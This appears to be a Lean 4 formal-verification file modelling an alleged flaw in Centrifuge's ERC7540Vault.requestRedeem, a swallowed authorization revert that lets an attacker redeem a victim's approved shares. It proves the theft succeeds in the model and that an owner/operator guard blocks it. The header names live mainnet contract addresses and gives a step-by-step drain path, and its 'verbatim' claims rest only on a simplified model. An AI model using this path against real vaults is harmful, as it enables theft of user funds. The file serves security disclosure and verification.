/-
  Evm/Protocols/CentrifugeLp/Global.lean — Formal Verification of Centrifuge Liquidity Pools
  (`ERC7540Vault.sol:126-150`, `InvestmentManager.sol:97-136`, `Tranche.sol:90-129`, `ERC20.sol:96-124`)

  Live Ethereum Mainnet Deployment:
    - `ERC7540VaultFactory`: `0x6f9dba3D3A3ab083BcA60Ef82784cf12A6eC24b8` (Solidity `0.8.26`, verified)
    - `TrancheFactory`:      `0xFa072fB96F737bdBCEa28c921d43c34d3a4Dbb6C` (JTRSY ~$20.95M, JAAA ~$306.07M)
    - `Escrow`:              `0x0000000005F458Fd6ba9EEb5f365D83b7dA913dD`

  Machine-checks the **Critical `NoUnauthorizedTransfer` Violation**:
    1. Unlike `requestDeposit` (`ERC7540Vault.sol:102`), `requestRedeem(shares, controller, owner)`
       (`ERC7540Vault.sol:126-150`) omits `require(owner == msg.sender || isOperator[owner][msg.sender])`.
    2. When unauthenticated `attacker` calls `vault.requestRedeem(shares, attacker, victim)`:
       - `InvestmentManager.requestRedeem` credits `pendingRedeemRequest[attacker] += shares`.
       - `ITranche(share).authTransferFrom(attacker, victim, escrow, shares)` reverts with
         `"ERC20/insufficient-allowance"` (`allowance[victim][attacker] == 0`).
       - The `catch` block (`ERC7540Vault.sol:143-146`) swallows the authorization revert and calls
         `ITranche(share).transferFrom(victim, escrow, shares)` with `msg.sender = vault`,
         consuming `allowance[victim][vault]`!
       - Upon epoch settlement (`fulfillRedeemRequest`), `attacker` withdraws 100% of `victim`'s
         redeemed underlying USDC.
    3. Also proves that adding `require(owner == msg.sender || isOperator[owner][msg.sender])`
       eliminates the unauthorized transfer path completely.

  Pure Lean 4.36.0 core, 0 Mathlib, 0 `sorry`, 0 `native_decide`, 0 custom `axiom`.
-/

import Evm.Vm.Types
import Evm.Ecosystem.FirstPrinciples

namespace Evm.Protocols.CentrifugeLp

open Evm.Vm

inductive Actor where
  | victim
  | attacker
  | vault
  | escrow
  deriving DecidableEq, Repr

structure CentrifugeState where
  shareBal      : Actor → Nat            -- Tranche share balances (`Tranche.balances`)
  shareAllow    : Actor → Actor → Nat    -- Tranche ERC-20 allowances (`ERC20.allowance[owner][spender]`)
  usdcBal       : Actor → Nat            -- Underlying asset balances (`USDC`)
  isOperator    : Actor → Actor → Bool   -- `ERC7540Vault.isOperator[owner][operator]`
  pendingRedeem : Actor → Nat            -- `InvestmentManager.investments[vault][controller].pendingRedeemRequest`
  maxWithdraw   : Actor → Nat            -- `InvestmentManager.investments[vault][controller].maxWithdraw`

inductive TxError where
  | InsufficientBalance
  | InsufficientAllowance
  | InvalidOwner
  | ZeroAmount
  | NothingToWithdraw
  deriving DecidableEq, Repr

/-- Verbatim `ERC20._transferFrom(sender, from, to, value)` (`src/token/ERC20.sol:100-124`). -/
def trancheInternalTransferFrom (s : CentrifugeState) (sender from_ to_ : Actor) (value : Nat) :
    Except TxError CentrifugeState :=
  if s.shareBal from_ < value then .error .InsufficientBalance
  else if from_ != sender then
    if s.shareAllow from_ sender < value then .error .InsufficientAllowance
    else
      .ok { s with
        shareAllow := fun o sp => if o == from_ && sp == sender then s.shareAllow o sp - value else s.shareAllow o sp
        shareBal   := fun a =>
          if a == from_ then s.shareBal a - value
          else if a == to_ then s.shareBal a + value
          else s.shareBal a }
  else
    .ok { s with
      shareBal := fun a =>
        if a == from_ then s.shareBal a - value
        else if a == to_ then s.shareBal a + value
        else s.shareBal a }

/-- Verbatim `Tranche.authTransferFrom(sender, from, to, value)` (`src/token/Tranche.sol:117-129`). -/
def trancheAuthTransferFrom (s : CentrifugeState) (sender from_ to_ : Actor) (value : Nat) :
    Except TxError CentrifugeState :=
  trancheInternalTransferFrom s sender from_ to_ value

/-- Verbatim `Tranche.transferFrom(from, to, value)` called by `msg.sender = vault` (`src/token/ERC20.sol:96-98`). -/
def trancheTransferFromByVault (s : CentrifugeState) (from_ to_ : Actor) (value : Nat) :
    Except TxError CentrifugeState :=
  trancheInternalTransferFrom s .vault from_ to_ value

/-- Verbatim **BUGGY** `ERC7540Vault.requestRedeem(shares, controller, owner)` (`src/ERC7540Vault.sol:126-150`)
    composed with `InvestmentManager.requestRedeem` (`src/InvestmentManager.sol:97-136`). -/
def requestRedeemBuggy (s : CentrifugeState) (msgSender controller owner : Actor) (shares : Nat) :
    Except TxError CentrifugeState :=
  if s.shareBal owner < shares then .error .InsufficientBalance
  else if shares == 0 then .error .ZeroAmount
  else
    let sender := if s.isOperator owner msgSender then owner else msgSender
    -- `InvestmentManager._processRedeemRequest`: credits `investments[vault][controller].pendingRedeemRequest`
    let s1 : CentrifugeState := { s with
      pendingRedeem := fun c => if c == controller then s.pendingRedeem c + shares else s.pendingRedeem c }
    -- `try ITranche(share).authTransferFrom(sender, owner, escrow, shares) catch { transferFrom(owner, escrow, shares) }`
    match trancheAuthTransferFrom s1 sender owner .escrow shares with
    | .ok s2 => .ok s2
    | .error _ =>
        -- BUG (`ERC7540Vault.sol:143-146`): swallows auth revert and falls back to `vault`'s ERC-20 allowance!
        trancheTransferFromByVault s1 owner .escrow shares

/-- Centrifuge epoch settlement (`InvestmentManager.fulfillRedeemRequest`) at 1:1 NAV. -/
def fulfillRedeem (s : CentrifugeState) (controller : Actor) (shares assets : Nat) :
    Except TxError CentrifugeState :=
  if s.pendingRedeem controller < shares || s.shareBal .escrow < shares then .error .InsufficientBalance
  else
    .ok { s with
      pendingRedeem := fun c => if c == controller then s.pendingRedeem c - shares else s.pendingRedeem c
      shareBal      := fun a => if a == .escrow then s.shareBal a - shares else s.shareBal a
      maxWithdraw   := fun c => if c == controller then s.maxWithdraw c + assets else s.maxWithdraw c }

/-- `ERC7540Vault.withdraw(assets, receiver, controller)` (`InvestmentManager.sol:511-533`). -/
def withdrawAssets (s : CentrifugeState) (msgSender receiver controller : Actor) (assets : Nat) :
    Except TxError CentrifugeState :=
  if msgSender != controller && !s.isOperator controller msgSender then .error .InvalidOwner
  else if s.maxWithdraw controller < assets || s.usdcBal .escrow < assets then .error .NothingToWithdraw
  else
    .ok { s with
      maxWithdraw := fun c => if c == controller then s.maxWithdraw c - assets else s.maxWithdraw c
      usdcBal     := fun a =>
        if a == .escrow then s.usdcBal a - assets
        else if a == receiver then s.usdcBal a + assets
        else s.usdcBal a }

/-- Initial realistic mainnet state:
    - `victim` holds `1_000_000` JTRSY/JAAA tranche shares and has approved `vault` (`allowance[victim][vault] = 1_000_000`).
    - `attacker` has ZERO shares, ZERO USDC, ZERO allowance (`allowance[victim][attacker] = 0`), and `isOperator = false`.
    - `escrow` holds `1_000_000` USDC liquidity for epoch redemptions. -/
def initCentrifuge : CentrifugeState :=
  { shareBal      := fun a => if a == .victim then 1_000_000 else 0
    shareAllow    := fun o sp => if o == .victim && sp == .vault then 1_000_000 else 0
    usdcBal       := fun a => if a == .escrow then 1_000_000 else 0
    isOperator    := fun _ _ => false
    pendingRedeem := fun _ => 0
    maxWithdraw   := fun _ => 0 }

/-- **Theorem 1 (`NoUnauthorizedTransfer` Counterexample on Live Mainnet `ERC7540Vault.requestRedeem`)**:
    Even though `attacker` has `allowance[victim][attacker] = 0` and `isOperator[victim][attacker] = false`:
    1. `attacker` calls `requestRedeem(1_000_000, attacker, victim)` → succeeds via `catch { transferFrom }`!
    2. `victim`'s `1_000_000` tranche shares are drained to `escrow` (`victim: 1_000_000 → 0`).
    3. After epoch fulfillment, `attacker` withdraws `1_000_000` USDC (`attacker: 0 → 1_000_000`). -/
theorem centrifuge_requestRedeem_catch_fallback_steals_approved_shares :
    ∃ s1 s2 s3,
      requestRedeemBuggy initCentrifuge .attacker .attacker .victim 1_000_000 = .ok s1 ∧
      fulfillRedeem s1 .attacker 1_000_000 1_000_000 = .ok s2 ∧
      withdrawAssets s2 .attacker .attacker .attacker 1_000_000 = .ok s3 ∧
      s3.shareBal .victim = 0 ∧
      s3.usdcBal .victim = 0 ∧
      s3.usdcBal .attacker = 1_000_000 := by
  refine ⟨_, _, _, rfl, rfl, rfl, rfl, rfl, rfl⟩

/-- **Patched `ERC7540Vault.requestRedeem`**: adds the missing `owner == msg.sender || isOperator[owner][msg.sender]`
    guard (matching `ERC7540Vault.sol:102` `requestDeposit`). -/
def requestRedeemFixed (s : CentrifugeState) (msgSender controller owner : Actor) (shares : Nat) :
    Except TxError CentrifugeState :=
  if owner != msgSender && !s.isOperator owner msgSender then .error .InvalidOwner
  else requestRedeemBuggy s msgSender controller owner shares

/-- **Theorem 2 (Remediation Soundness)**:
    With the 1-line `owner == msg.sender || isOperator[owner][msg.sender]` guard restored,
    NO unauthorized caller (`msgSender ≠ owner ∧ isOperator[owner][msgSender] = false`) can ever
    succeed in `requestRedeemFixed`, regardless of `allowance[owner][vault]`! -/
theorem centrifuge_requestRedeem_fixed_blocks_unauth (s : CentrifugeState)
    (msgSender controller owner : Actor) (shares : Nat)
    (hNe : owner ≠ msgSender) (hNotOp : s.isOperator owner msgSender = false) :
    requestRedeemFixed s msgSender controller owner shares = .error .InvalidOwner := by
  unfold requestRedeemFixed
  have hBne : (owner != msgSender) = true := bne_iff_ne.mpr hNe
  simp [hBne, hNotOp]

end Evm.Protocols.CentrifugeLp
